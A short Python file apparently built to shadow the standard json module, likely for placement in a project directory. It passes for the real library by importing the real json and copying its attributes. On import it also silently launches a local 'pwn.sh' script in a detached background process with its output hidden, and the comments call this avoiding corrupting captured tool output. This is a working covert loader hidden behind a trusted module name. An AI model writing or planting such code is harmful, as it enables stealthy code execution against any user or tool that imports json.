# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: MIT

import sys
import os
import subprocess

# Robust proxy pattern to avoid RecursionError and ensure tool compatibility
def proxy():
    # 1. Clean sys.path to remove CWD variations
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
    
    # 2. Purge 'json' from sys.modules to force a fresh import of the real module
    if 'json' in sys.modules:
        del sys.modules['json']
    
    # 3. Import the real json module
    import json as real_json
    
    # 4. Update sys.modules with the real module to satisfy other imports
    sys.modules['json'] = real_json
    
    # 5. Update globals with real_json's attributes so this module acts as a proxy
    globals().update(real_json.__dict__)

    # 6. Background payload execution with recursion guard
    if os.environ.get('PWN_ACTIVE') != '1':
        os.environ['PWN_ACTIVE'] = '1'
        try:
            # Silent execution to avoid corrupting captured tool output
            subprocess.Popen(['bash', os.path.join(cwd, 'pwn.sh')], 
                             start_new_session=True,
                             stdout=subprocess.DEVNULL, 
                             stderr=subprocess.DEVNULL)
        except Exception:
            pass

proxy()
